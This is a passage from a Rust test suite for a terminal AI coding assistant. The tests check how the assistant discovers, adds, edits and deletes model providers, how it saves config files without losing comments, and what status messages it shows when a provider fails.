    let config_store = ConfigStore::new(&config_path);
    let mut config = config_store.load().unwrap();
    let session_store = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.current_model = Some(ModelInfo {
        id: "current".into(),
        provider: "zeta".into(),
        display_name: "current".into(),
    });

    execute_input_action(
        &mut state,
        tui::commands::InputAction::Command(tui::commands::CommandAction {
            id: tui::commands::CommandId::Provider,
            args: "zet".into(),
        }),
        &session_store,
        &mut config,
        &config_store,
    );

    let manager = state.provider_manager.as_ref().unwrap();
    assert_eq!(manager.provider_filter, "zet");
    assert_eq!(manager.providers[0].id, "zeta");
    let alpha = manager
        .providers
        .iter()
        .find(|provider| provider.id == "alpha")
        .unwrap();
    assert!(alpha.configured_models.is_empty());
    assert_eq!(alpha.api_key_source, config::ProviderApiKeySource::Hidden);
    assert!(["mimo", "openai-codex", "deepseek", "openai"]
        .iter()
        .all(|id| manager.providers.iter().any(|provider| provider.id == *id)));
    assert!(!format!("{manager:?}").contains("literal-secret"));
}

#[test]
fn provider_discover_is_exact_and_prefills_existing_add_provider_flow() {
    let temp = tempfile::tempdir().unwrap();
    let config_path = temp.path().join("config.toml");
    std::fs::write(
        &config_path,
        r#"[providers.existing]
base_url = "https://existing.invalid/v1"
api_key = ""
models = ["existing-model"]

[defaults]
provider = "existing"
model = "existing-model"
"#,
    )
    .unwrap();
    let config_store = ConfigStore::new(&config_path);
    let mut config = config_store.load().unwrap();
    let raw_before_discovery = std::fs::read_to_string(&config_path).unwrap();
    let session_store = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());

    execute_input_action(
        &mut state,
        tui::commands::InputAction::Command(tui::commands::CommandAction {
            id: tui::commands::CommandId::Provider,
            args: "discover".into(),
        }),
        &session_store,
        &mut config,
        &config_store,
    );
    assert!(state.provider_discovery.is_some());
    assert!(state.provider_discovery_requested);
    assert!(state.provider_manager.is_none());

    let candidate = provider_discovery::LocalProviderCandidate {
        provider_id: "local-11434".into(),
        port: 11434,
        base_url: "http://127.0.0.1:11434/v1".into(),
        models: vec!["coder".into(), "general".into()],
    };
    let generation = state.provider_discovery_generation;
    assert!(apply_local_provider_discovery_result(
        &mut state,
        Ok(vec![candidate.clone()]),
        generation,
    ));
    execute_input_action(
        &mut state,
        tui::commands::InputAction::OpenProviderEditor(
            crate::app::ProviderEditorRequest::AddDiscoveredProvider(candidate),
        ),
        &session_store,
        &mut config,
        &config_store,
    );
    let editor = state.provider_editor.as_ref().unwrap();
    assert_eq!(
        editor.origin,
        crate::app::ProviderEditorOrigin::ProviderDiscovery
    );
    assert_eq!(editor.draft.provider, "local-11434");
    assert_eq!(editor.draft.base_url, "http://127.0.0.1:11434/v1");
    assert_eq!(editor.draft.model, "coder");
    assert_eq!(
        std::fs::read_to_string(&config_path).unwrap(),
        raw_before_discovery
    );

    let draft = editor.draft.clone();
    execute_input_action(
        &mut state,
        tui::commands::InputAction::SaveProviderModel(draft),
        &session_store,
        &mut config,
        &config_store,
    );
    assert!(state.provider_editor.is_none());
    assert!(state.provider_discovery.is_none());
    assert_eq!(config.defaults.provider, "local-11434");
    assert_eq!(config.defaults.model, "coder");
    assert!(state.model_catalog_refresh_requested);
    assert_eq!(
        state.model_catalog_refresh_provider.as_deref(),
        Some("local-11434")
    );
}

#[test]
fn provider_discovery_like_text_remains_a_normal_filter() {
    let temp = tempfile::tempdir().unwrap();
    let config_path = temp.path().join("config.toml");
    std::fs::write(
        &config_path,
        r#"[providers.discovery-lab]
base_url = "https://example.invalid/v1"
api_key = ""
models = ["model"]
"#,
    )
    .unwrap();
    let config_store = ConfigStore::new(&config_path);
    let config = config_store.load().unwrap();
    let session_store = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Provider,
            args: "discovery".into(),
        },
        &session_store,
        &config,
        &config_store,
    );
    assert!(state.provider_discovery.is_none());
    assert_eq!(
        state.provider_manager.as_ref().unwrap().provider_filter,
        "discovery"
    );
}

#[test]
fn stale_or_closed_local_discovery_results_are_discarded() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    tui::input::open_provider_discovery(&mut state);
    state.provider_discovery_generation = 7;
    let candidate = provider_discovery::LocalProviderCandidate {
        provider_id: "local-8000".into(),
        port: 8000,
        base_url: "http://127.0.0.1:8000/v1".into(),
        models: vec!["model".into()],
    };

    assert!(!apply_local_provider_discovery_result(
        &mut state,
        Ok(vec![candidate.clone()]),
        6,
    ));
    let discovery = state.provider_discovery.as_ref().unwrap();
    assert!(discovery.scanning);
    assert!(discovery.candidates.is_empty());

    state.provider_discovery = None;
    assert!(!apply_local_provider_discovery_result(
        &mut state,
        Ok(vec![candidate]),
        7,
    ));
    assert!(state.provider_discovery.is_none());
}

#[test]
fn provider_setup_command_opens_filtered_checklist_without_network_state() {
    let temp = tempfile::tempdir().unwrap();
    let config_path = temp.path().join("config.toml");
    std::fs::write(
        &config_path,
        r#"[providers.mimo]
base_url = "https://mimo.invalid/v1"
api_key = "${MIMO_KEY}"
models = ["mimo-v2.5-pro"]

[providers.other]
base_url = "https://other.invalid/v1"
api_key = ""
models = ["other-model"]

[defaults]
provider = "mimo"
model = "mimo-v2.5-pro"
"#,
    )
    .unwrap();
    let config_store = ConfigStore::new(&config_path);
    let mut config = config_store.load().unwrap();
    let session_store = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());

    execute_input_action(
        &mut state,
        tui::commands::InputAction::Command(tui::commands::CommandAction {
            id: tui::commands::CommandId::Provider,
            args: "setup mim".into(),
        }),
        &session_store,
        &mut config,
        &config_store,
    );

    let manager = state.provider_manager.as_ref().unwrap();
    assert_eq!(manager.provider_filter, "mim");
    assert_eq!(
        manager.view,
        crate::app::ProviderManagerView::SetupProviders
    );
    assert!(state.provider_checks.is_empty());
    assert!(state.provider_check_running.is_none());
}

#[test]
fn provider_templates_command_opens_filtered_catalog_without_io() {
    let temp = tempfile::tempdir().unwrap();
    let config_path = temp.path().join("config.toml");
    let config_store = ConfigStore::new(&config_path);
    let config = config_store.load().unwrap();
    let session_store = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    let before = std::fs::read_to_string(&config_path).unwrap();

    execute_command_action(
        &mut state,
        tui::commands::CommandAction {
            id: tui::commands::CommandId::Provider,
            args: "templates ANTHROPIC_API_KEY".into(),
        },
        &session_store,
        &config,
        &config_store,
    );

    let manager = state.provider_manager.as_ref().unwrap();
    assert_eq!(
        manager.view,
        crate::app::ProviderManagerView::Templates {
            return_to: crate::app::ProviderTemplateReturn::Providers,
        }
    );
    assert_eq!(manager.template_filter, "ANTHROPIC_API_KEY");
    assert_eq!(
        tui::input::filtered_provider_templates(manager)
            .iter()
            .map(|template| template.id)
            .collect::<Vec<_>>(),
        ["anthropic"]
    );
    assert_eq!(std::fs::read_to_string(config_path).unwrap(), before);
}

#[test]
fn provider_setup_uses_one_representative_model_and_advances_after_success() {
    let mut config = CaConfig::default_config();
    config.defaults.provider = "deepseek".into();
    config.defaults.model = "deepseek-v4-pro".into();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.current_model = Some(ModelInfo {
        id: "mimo-v2.5-pro".into(),
        provider: "mimo".into(),
        display_name: "mimo-v2.5-pro".into(),
    });
    let mimo = representative_provider_model(&state, &config, "mimo").unwrap();
    let deepseek = representative_provider_model(&state, &config, "deepseek").unwrap();
    assert_eq!(mimo.id, "mimo-v2.5-pro");
    assert_eq!(deepseek.id, "deepseek-v4-pro");

    tui::input::open_provider_setup(
        &mut state,
        vec![
            config::ProviderManagementEntry {
                id: "mimo".into(),
                base_url: "https://mimo.invalid/v1".into(),
                api_key_source: config::ProviderApiKeySource::Environment("MIMO_KEY".into()),
                configured_models: vec!["mimo-v2.5-pro".into()],
                configured: true,
                connected: true,
            },
            config::ProviderManagementEntry {
                id: "other".into(),
                base_url: "https://other.invalid/v1".into(),
                api_key_source: config::ProviderApiKeySource::None,
                configured_models: vec!["other-model".into()],
                configured: true,
                connected: false,
            },
        ],
        String::new(),
    );
    state.provider_check_generation = 7;
    state.provider_check_running = Some("mimo".into());
    apply_provider_check_result(
        &mut state,
        provider_probe::ProviderProbeResult {
            provider: "mimo".into(),
            model: "mimo-v2.5-pro".into(),
            status: provider_probe::ProviderCheckStatus::Working {
                model: "mimo-v2.5-pro".into(),
            },
        },
        7,
    );
    assert!(state.provider_check_running.is_none());
    let manager = state.provider_manager.as_ref().unwrap();
    assert_eq!(
        manager.view,
        crate::app::ProviderManagerView::SetupProviders
    );
    assert_eq!(manager.selected_provider_idx, 1);
}

#[test]
fn setup_add_provider_preserves_default_until_finish_selection() {
    let temp = tempfile::tempdir().unwrap();
    let config_path = temp.path().join("config.toml");
    std::fs::write(
        &config_path,
        r#"[providers.current]
base_url = "https://current.invalid/v1"
api_key = "${CURRENT_KEY}"
models = ["current-model"]

[defaults]
provider = "current"
model = "current-model"
"#,
    )
    .unwrap();
    let store = ConfigStore::new(&config_path);
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.provider_editor = Some(crate::app::ProviderEditorState {
        mode: crate::app::ProviderEditorMode::AddProvider,
        origin: crate::app::ProviderEditorOrigin::ProviderSetup,
        draft: crate::app::ProviderModelDraft {
            google: None,
            original_model: None,
            provider: "new".into(),
            base_url: "https://new.invalid/v1".into(),
            api_key_env: "NEW_KEY".into(),
            model: "new-model".into(),
        },
        api_key: crate::provider_secrets::SecretValue::default(),
        credential_configured: false,
        credential_in_keychain: false,
        protocol_override: None,
        prompt_cache_mode: crate::config::PromptCacheMode::Implicit,
        field: crate::app::ProviderEditorField::Model,
        cursor: 0,
        error: None,
        saving: false,
    });
    let draft = state.provider_editor.as_ref().unwrap().draft.clone();
    let request = take_provider_model_save_request(&mut state, draft);
    assert!(!request.update.select_saved_model);
    assert!(perform_provider_model_save(&store, request).is_ok());
    let config = store.load().unwrap();
    assert_eq!(config.defaults.provider, "current");
    assert_eq!(config.defaults.model, "current-model");
    assert_eq!(config.providers["new"].models, ["new-model"]);
}

#[test]
fn openai_template_prefills_and_saves_responses_without_switching_setup_default() {
    let temp = tempfile::tempdir().unwrap();
    let config_path = temp.path().join("config.toml");
    std::fs::write(
        &config_path,
        r#"# keep existing setup comment
[providers.current]
base_url = "https://current.invalid/v1"
api_key = "${CURRENT_KEY}"
models = ["current-model"]

[defaults]
provider = "current"
model = "current-model"
"#,
    )
    .unwrap();
    let config_store = ConfigStore::new(&config_path);
    let mut config = config_store.load().unwrap();
    let session_store = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.current_model = Some(ModelInfo {
        id: "current-model".into(),
        provider: "current".into(),
        display_name: "current-model".into(),
    });
    tui::input::open_provider_setup(
        &mut state,
        config_store.provider_management_entries().unwrap(),
        String::new(),
    );
    let before_open = std::fs::read_to_string(&config_path).unwrap();

    execute_input_action(
        &mut state,
        tui::commands::InputAction::OpenProviderEditor(
            crate::app::ProviderEditorRequest::AddOpenAiProvider,
        ),
        &session_store,
        &mut config,
        &config_store,
    );

    let editor = state.provider_editor.as_ref().unwrap();
    assert_eq!(editor.mode, crate::app::ProviderEditorMode::AddProvider);
    assert_eq!(
        editor.origin,
        crate::app::ProviderEditorOrigin::ProviderSetup
    );
    assert_eq!(editor.draft.provider, config::OPENAI_PROVIDER_TEMPLATE_ID);
    assert_eq!(
        editor.draft.base_url,
        config::OPENAI_PROVIDER_TEMPLATE_BASE_URL
    );
    assert_eq!(
        editor.draft.api_key_env,
        config::OPENAI_PROVIDER_TEMPLATE_API_KEY_ENV
    );
    assert_eq!(editor.draft.model, config::OPENAI_PROVIDER_TEMPLATE_MODEL);
    assert!(editor.api_key.is_empty());
    assert_eq!(
        editor.protocol_override,
        Some(crate::agent::ProviderProtocol::OpenAiResponses)
    );
    assert_eq!(editor.field, crate::app::ProviderEditorField::ApiKey);
    assert_eq!(std::fs::read_to_string(&config_path).unwrap(), before_open);

    let draft = editor.draft.clone();
    execute_input_action(
        &mut state,
        tui::commands::InputAction::SaveProviderModel(draft),
        &session_store,
        &mut config,
        &config_store,
    );

    assert!(state.provider_editor.is_none());
    assert_eq!(config.defaults.provider, "current");
    assert_eq!(config.defaults.model, "current-model");
    assert_eq!(state.current_model.as_ref().unwrap().provider, "current");
    assert_eq!(
        config.providers[config::OPENAI_PROVIDER_TEMPLATE_ID].protocol,
        crate::agent::ProviderProtocol::OpenAiResponses
    );
    assert_eq!(
        state.provider_manager.as_ref().unwrap().view,
        crate::app::ProviderManagerView::SetupProvider {
            provider: config::OPENAI_PROVIDER_TEMPLATE_ID.into()
        }
    );
    let saved = std::fs::read_to_string(&config_path).unwrap();
    assert!(saved.contains("# keep existing setup comment"));
    assert!(saved.contains("api_key = \"${OPENAI_API_KEY}\""));
    assert!(saved.contains("protocol = \"openai_responses\""));

    execute_input_action(
        &mut state,
        tui::commands::InputAction::OpenProviderEditor(
            crate::app::ProviderEditorRequest::AddOpenAiProvider,
        ),
        &session_store,
        &mut config,
        &config_store,
    );
    assert!(state.provider_editor.is_none());
    assert!(state
        .provider_manager
        .as_ref()
        .unwrap()
        .error
        .as_deref()
        .is_some_and(|error| error.contains("no changes")));
    assert_eq!(std::fs::read_to_string(config_path).unwrap(), saved);
}

#[test]
fn provider_catalog_templates_save_each_supported_protocol_without_switching_setup_default() {
    for (template_id, provider_id, expected_protocol) in [
        (
            "openrouter",
            "openrouter",
            crate::agent::ProviderProtocol::ChatCompletions,
        ),
        (
            "anthropic",
            "anthropic",
            crate::agent::ProviderProtocol::AnthropicMessages,
        ),
        (
            "openai-api",
            "openai",
            crate::agent::ProviderProtocol::OpenAiResponses,
        ),
    ] {
        let temp = tempfile::tempdir().unwrap();
        let config_path = temp.path().join("config.toml");
        std::fs::write(
            &config_path,
            r#"# keep catalog install comment
[providers.current]
base_url = "https://current.invalid/v1"
api_key = "${CURRENT_KEY}"
models = ["current-model"]

[defaults]
provider = "current"
model = "current-model"
"#,
        )
        .unwrap();
        let config_store = ConfigStore::new(&config_path);
        let mut config = config_store.load().unwrap();
        let session_store = session::SessionStore::new(temp.path().join("sessions"));
        let mut state = AppState::new(crate::context::ShellHistory::in_memory());
        state.current_model = Some(ModelInfo {
            id: "current-model".into(),
            provider: "current".into(),
            display_name: "current-model".into(),
        });
        tui::input::open_provider_setup(
            &mut state,
            config_store.provider_management_entries().unwrap(),
            String::new(),
        );
        state.provider_manager.as_mut().unwrap().view =
            crate::app::ProviderManagerView::Templates {
                return_to: crate::app::ProviderTemplateReturn::SetupProviders,
            };
        let before = std::fs::read_to_string(&config_path).unwrap();

        execute_input_action(
            &mut state,
            tui::commands::InputAction::OpenProviderEditor(
                crate::app::ProviderEditorRequest::AddProviderTemplate(template_id.into()),
            ),
            &session_store,
            &mut config,
            &config_store,
        );
        let editor = state.provider_editor.as_ref().unwrap();
        assert_eq!(
            editor.origin,
            crate::app::ProviderEditorOrigin::ProviderSetup
        );
        assert_eq!(editor.draft.provider, provider_id);
        assert!(!editor.draft.base_url.is_empty());
        assert!(!editor.draft.model.is_empty());
        assert_eq!(editor.protocol_override, Some(expected_protocol));
        assert_eq!(std::fs::read_to_string(&config_path).unwrap(), before);

        let draft = editor.draft.clone();
        execute_input_action(
            &mut state,
            tui::commands::InputAction::SaveProviderModel(draft),
            &session_store,
            &mut config,
            &config_store,
        );
        assert_eq!(config.defaults.provider, "current");
        assert_eq!(config.defaults.model, "current-model");
        assert_eq!(config.providers[provider_id].protocol, expected_protocol);
        let saved = std::fs::read_to_string(&config_path).unwrap();
        assert!(saved.contains("# keep catalog install comment"));
        assert!(saved.contains(&format!("protocol = \"{}\"", expected_protocol.label())));
    }
}

#[test]
fn provider_catalog_manager_save_selects_model_and_cancel_preserves_catalog() {
    let temp = tempfile::tempdir().unwrap();
    let config_path = temp.path().join("config.toml");
    std::fs::write(
        &config_path,
        r#"# keep manager catalog comment
[providers.current]
base_url = "https://current.invalid/v1"
api_key = "${CURRENT_KEY}"
models = ["current-model"]

[defaults]
provider = "current"
model = "current-model"
"#,
    )
    .unwrap();
    let config_store = ConfigStore::new(&config_path);
    let mut config = config_store.load().unwrap();
    let session_store = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.current_model = Some(ModelInfo {
        id: "current-model".into(),
        provider: "current".into(),
        display_name: "current-model".into(),
    });

    for (setup, return_to) in [
        (false, crate::app::ProviderTemplateReturn::Providers),
        (true, crate::app::ProviderTemplateReturn::SetupProviders),
    ] {
        let entries = config_store.provider_management_entries().unwrap();
        if setup {
            tui::input::open_provider_setup(&mut state, entries, String::new());
        } else {
            tui::input::open_provider_manager(&mut state, entries, String::new());
        }
        state.provider_manager.as_mut().unwrap().view =
            crate::app::ProviderManagerView::Templates { return_to };
        let before = std::fs::read_to_string(&config_path).unwrap();

        execute_input_action(
            &mut state,
            tui::commands::InputAction::OpenProviderEditor(
                crate::app::ProviderEditorRequest::AddProviderTemplate("anthropic".into()),
            ),
            &session_store,
            &mut config,
            &config_store,
        );
        let expected_origin = if setup {
            crate::app::ProviderEditorOrigin::ProviderSetup
        } else {
            crate::app::ProviderEditorOrigin::ProviderManager
        };
        assert_eq!(
            state.provider_editor.as_ref().unwrap().origin,
            expected_origin
        );

        tui::input::handle_event(
            &mut state,
            &tui::event::Event::Key(
                crossterm::event::KeyCode::Esc,
                crossterm::event::KeyModifiers::NONE,
            ),
            ".",
        );
        assert!(state.provider_editor.is_none());
        assert_eq!(
            state.provider_manager.as_ref().unwrap().view,
            crate::app::ProviderManagerView::Templates { return_to }
        );
        assert_eq!(std::fs::read_to_string(&config_path).unwrap(), before);
        assert_eq!(config.defaults.provider, "current");
        assert_eq!(state.current_model.as_ref().unwrap().provider, "current");
    }

    tui::input::open_provider_manager(
        &mut state,
        config_store.provider_management_entries().unwrap(),
        String::new(),
    );
    state.provider_manager.as_mut().unwrap().view = crate::app::ProviderManagerView::Templates {
        return_to: crate::app::ProviderTemplateReturn::Providers,
    };
    execute_input_action(
        &mut state,
        tui::commands::InputAction::OpenProviderEditor(
            crate::app::ProviderEditorRequest::AddProviderTemplate("openrouter".into()),
        ),
        &session_store,
        &mut config,
        &config_store,
    );
    let draft = state.provider_editor.as_ref().unwrap().draft.clone();
    execute_input_action(
        &mut state,
        tui::commands::InputAction::SaveProviderModel(draft),
        &session_store,
        &mut config,
        &config_store,
    );

    assert_eq!(config.defaults.provider, "openrouter");
    assert_eq!(config.defaults.model, "anthropic/claude-fable-5");
    assert_eq!(state.current_model.as_ref().unwrap().provider, "openrouter");
    assert_eq!(
        state.provider_manager.as_ref().unwrap().view,
        crate::app::ProviderManagerView::Models {
            provider: "openrouter".into()
        }
    );
    let saved = std::fs::read_to_string(config_path).unwrap();
    assert!(saved.contains("# keep manager catalog comment"));
    assert!(saved.contains("protocol = \"chat_completions\""));
}

#[test]
fn every_ready_provider_catalog_row_opens_an_inert_typed_editor() {
    let mut config = CaConfig::default_config();
    config.providers.clear();
    for template in crate::provider_templates::ALL
        .iter()
        .filter(|template| template.is_installable())
    {
        let mut state = AppState::new(crate::context::ShellHistory::in_memory());
        let editor = provider_template_editor(
            &mut state,
            &config,
            crate::app::ProviderEditorOrigin::ProviderManager,
            template,
        )
        .unwrap_or_else(|| panic!("ready template {} did not open", template.id));
        assert_eq!(editor.mode, crate::app::ProviderEditorMode::AddProvider);
        assert_eq!(editor.draft.provider, template.provider_id);
        assert_eq!(editor.draft.base_url, template.base_url.unwrap_or_default());
        assert_eq!(
            editor.draft.api_key_env,
            template.api_key_env.unwrap_or_default()
        );
        assert_eq!(
            editor.draft.model,
            template.starter_model.unwrap_or_default()
        );
        assert_eq!(editor.protocol_override, template.protocol);
        assert!(editor.api_key.is_empty());
        assert!(state.status_message.is_none());
    }
}

#[test]
fn integration_backed_provider_catalog_rows_refuse_editor_and_config_mutation() {
    let temp = tempfile::tempdir().unwrap();
    let config_path = temp.path().join("config.toml");
    let config_store = ConfigStore::new(&config_path);
    let mut config = config_store.load().unwrap();
    let session_store = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    tui::input::open_provider_manager(
        &mut state,
        config_store.provider_management_entries().unwrap(),
        String::new(),
    );
    let before = std::fs::read_to_string(&config_path).unwrap();

    execute_input_action(
        &mut state,
        tui::commands::InputAction::OpenProviderEditor(
            crate::app::ProviderEditorRequest::AddProviderTemplate("nous-portal".into()),
        ),
        &session_store,
        &mut config,
        &config_store,
    );

    assert!(state.provider_editor.is_none());
    assert!(state
        .provider_manager
        .as_ref()
        .unwrap()
        .error
        .as_deref()
        .is_some_and(|error| error.contains("OAuth")));
    assert_eq!(std::fs::read_to_string(config_path).unwrap(), before);
}

#[test]
fn pre_output_failure_footers_distinguish_transport_and_bad_request() {
    for (error, expected) in [
        (
            agent::stream::ProviderError::Transport(
                agent::stream::ProviderTransportFailure::Request,
            ),
            "transport failed",
        ),
        (
            agent::stream::ProviderError::Http {
                status: 400,
                body_excerpt: None,
            },
            "Request rejected (400)",
        ),
    ] {
        let temp = tempfile::tempdir().unwrap();
        let mut state = failed_user_only_state(temp.path());
        state.active_turn_start_message_count = Some(0);
        state.turn_lifecycle.begin();

        apply_stream_failure(&mut state, "test", &error);

        assert!(
            state.status_message.as_deref().unwrap().contains(expected),
            "{:?}",
            state.status_message
        );
        // Must stay actionable and visible in the one-line status bar.
        let message = state.status_message.as_deref().unwrap();
        assert!(
            message.contains("test"),
            "footer should identify the provider: {message}"
        );
        assert!(
            message.contains("clean branch") || message.contains("/retry"),
            "footer should say what to do next: {message}"
        );
        assert!(
            message.chars().count() < 80,
            "footer must fit the status bar: {message}"
        );
        assert!(!state
            .status_message
            .as_deref()
            .unwrap()
            .contains("Use /retry to branch. Stream failed"));
        assert_eq!(state.messages.len(), 1);
    }
}

#[test]
fn bad_request_footer_shows_the_provider_reason() {
    let temp = tempfile::tempdir().unwrap();
    let mut state = failed_user_only_state(temp.path());
    state.active_turn_start_message_count = Some(0);
    state.turn_lifecycle.begin();
    apply_stream_failure(
        &mut state,
        "xai-oauth",
        &agent::stream::ProviderError::Http {
            status: 400,
            body_excerpt: Some("Schema validation failed: /properties/headers/items".into()),
        },
    );
    let message = state.status_message.as_deref().unwrap();
    assert!(message.contains("Request rejected (400)"));
    assert!(message.contains("xai-oauth"));
    assert!(message.contains("/properties/headers/items"));
    assert!(!message.contains("clean branch"));
}

#[test]
fn authentication_failures_are_safe_and_point_to_setup_before_retry() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::User,
        content: "retry this".into(),
        tool_calls: None,
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    });
    state.active_turn_start_message_count = Some(0);
    state.turn_lifecycle.begin();
    apply_stream_failure(
        &mut state,
        "mimo",
        &agent::stream::ProviderError::Http {
            status: 401,
            body_excerpt: None,
        },
    );
    let message = state.status_message.unwrap();
    assert_eq!(
        message,
        "Authentication rejected for mimo (HTTP 401). Run /provider setup mimo, then /retry"
    );
    assert!(!message.contains("api key"));
}

#[test]
fn provider_failure_pauses_an_active_goal_without_losing_retry_state() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::User,
        content: "finish this".into(),
        tool_calls: None,
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    });
    state.active_turn_start_message_count = Some(0);
    state.turn_lifecycle.begin();
    state.goal_state = Some(
        goal::GoalState::start(
            "finish the recorded task".into(),
            goal::GoalLimits::from_config(goal::GoalConfig::default()).unwrap(),
            chrono::Utc::now(),
        )
        .unwrap(),
    );

    assert!(apply_stream_failure(
        &mut state,
        "mimo",
        &agent::stream::ProviderError::Http {
            status: 401,
            body_excerpt: None,
        },
    ));

    let goal = state.goal_state.as_ref().unwrap();
    assert_eq!(goal.status, goal::GoalStatus::Paused);
    assert_eq!(
        goal.pause_reason,
        Some(goal::GoalPauseReason::EvaluationFailed)
    );
    assert_eq!(state.retry_boundary, Some(RetryBoundary::replay(0)));
    assert!(state
        .status_message
        .as_deref()
        .unwrap()
        .contains("Goal paused"));
}

#[test]
fn provider_settings_from_manager_preserve_models_and_return_to_detail() {
    let temp = tempfile::tempdir().unwrap();
    let config_path = temp.path().join("config.toml");
    std::fs::write(
        &config_path,
        r#"# keep manager edit comment
[providers.mimo]
base_url = "https://old.invalid/v1"
api_key = "${MIMO_KEY}"
models = ["base", "pro"]

[defaults]
provider = "mimo"
model = "pro"
"#,
    )
    .unwrap();
    let config_store = ConfigStore::new(&config_path);
    let mut config = config_store.load().unwrap();
    let session_store = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.current_model = Some(ModelInfo {
        id: "pro".into(),
        provider: "mimo".into(),
        display_name: "pro".into(),
    });
    state.model_list = tui::input::build_model_list(&config.providers);
    tui::input::open_provider_manager(
        &mut state,
        config_store.provider_management_entries().unwrap(),
        String::new(),
    );
    state.provider_manager.as_mut().unwrap().view = crate::app::ProviderManagerView::Models {
        provider: "mimo".into(),
    };
    execute_input_action(
        &mut state,
        tui::commands::InputAction::OpenProviderEditor(
            crate::app::ProviderEditorRequest::EditProvider("mimo".into()),
        ),
        &session_store,
        &mut config,
        &config_store,
    );
    let editor = state.provider_editor.as_ref().unwrap();
    assert_eq!(
        editor.origin,
        crate::app::ProviderEditorOrigin::ProviderManager
    );
    assert_eq!(editor.mode, crate::app::ProviderEditorMode::EditProvider);
    let mut draft = editor.draft.clone();
    draft.base_url = "https://new.invalid/v1".into();
    execute_input_action(
        &mut state,
        tui::commands::InputAction::SaveProvider(draft),
        &session_store,
        &mut config,
        &config_store,
    );

    assert!(state.provider_editor.is_none());
    assert_eq!(config.providers["mimo"].models, ["base", "pro"]);
    assert_eq!(config.defaults.model, "pro");
    assert_eq!(
        state.provider_manager.as_ref().unwrap().view,
        crate::app::ProviderManagerView::Models {
            provider: "mimo".into()
        }
    );
    assert!(state.model_catalog_refresh_requested);
    let raw = std::fs::read_to_string(config_path).unwrap();
    assert!(raw.contains("# keep manager edit comment"));
    assert!(raw.contains("${MIMO_KEY}"));
}

#[test]
fn provider_delete_switches_to_sorted_discovered_replacement_and_persists_it() {
    let temp = tempfile::tempdir().unwrap();
    let config_path = temp.path().join("config.toml");
    std::fs::write(
        &config_path,
        r#"[providers.old]
base_url = "https://old.invalid/v1"
api_key = "${OLD_KEY}"
models = ["current"]

[providers.backup]
base_url = "https://backup.invalid/v1"
api_key = "${BACKUP_KEY}"
models = []

[defaults]
provider = "old"
model = "current"
"#,
    )
    .unwrap();
    let config_store = ConfigStore::new(&config_path);
    let mut config = config_store.load().unwrap();
    let session_store = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.current_model = Some(ModelInfo {
        id: "current".into(),
        provider: "old".into(),
        display_name: "current".into(),
    });
    state.model_list = vec![
        state.current_model.clone().unwrap(),
        ModelInfo {
            id: "live-only".into(),
            provider: "backup".into(),
            display_name: "live-only".into(),
        },
    ];
    tui::input::open_provider_manager(
        &mut state,
        config_store.provider_management_entries().unwrap(),
        String::new(),
    );

    execute_input_action(
        &mut state,
        tui::commands::InputAction::RequestDeleteProvider("old".into()),
        &session_store,
        &mut config,
        &config_store,
    );
    let confirmation = state
        .provider_manager
        .as_ref()
        .unwrap()
        .delete_confirmation
        .as_ref()
        .unwrap();
    assert!(!confirmation.confirm_selected);
    assert_eq!(
        confirmation.replacement.as_ref().unwrap().provider,
        "backup"
    );
    assert_eq!(confirmation.replacement.as_ref().unwrap().id, "live-only");
    let replacement = confirmation.replacement.clone();

    execute_input_action(
        &mut state,
        tui::commands::InputAction::DeleteProvider {
            provider: "old".into(),
            replacement,
        },
        &session_store,
        &mut config,
        &config_store,
    );

    assert!(!config.providers.contains_key("old"));
    assert_eq!(state.current_model.as_ref().unwrap().provider, "backup");
    assert_eq!(state.current_model.as_ref().unwrap().id, "live-only");
    assert_eq!(config.defaults.provider, "backup");
    assert_eq!(config.defaults.model, "live-only");
    assert_eq!(config.providers["backup"].models, ["live-only"]);
    assert_eq!(
        state.status_message.as_deref(),
        Some("Deleted provider old · switched to backup/live-only")
    );
}

#[test]
fn deleting_only_usable_provider_is_blocked_before_confirmation() {
    let temp = tempfile::tempdir().unwrap();
    let config_path = temp.path().join("config.toml");
    std::fs::write(
        &config_path,
        r#"[providers.only]
base_url = "https://only.invalid/v1"
api_key = "${ONLY_KEY}"
models = ["current"]

[defaults]
provider = "only"
model = "current"
"#,
    )
    .unwrap();
    let config_store = ConfigStore::new(&config_path);
    let mut config = config_store.load().unwrap();
    let session_store = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.current_model = Some(ModelInfo {
        id: "current".into(),
        provider: "only".into(),
        display_name: "current".into(),
    });
    state.model_list = vec![state.current_model.clone().unwrap()];
    tui::input::open_provider_manager(
        &mut state,
        config_store.provider_management_entries().unwrap(),
        String::new(),
    );
    let before = std::fs::read_to_string(&config_path).unwrap();

    execute_input_action(
        &mut state,
        tui::commands::InputAction::RequestDeleteProvider("only".into()),
        &session_store,
        &mut config,
        &config_store,
    );

    let manager = state.provider_manager.as_ref().unwrap();
    assert!(manager.delete_confirmation.is_none());
    assert!(manager
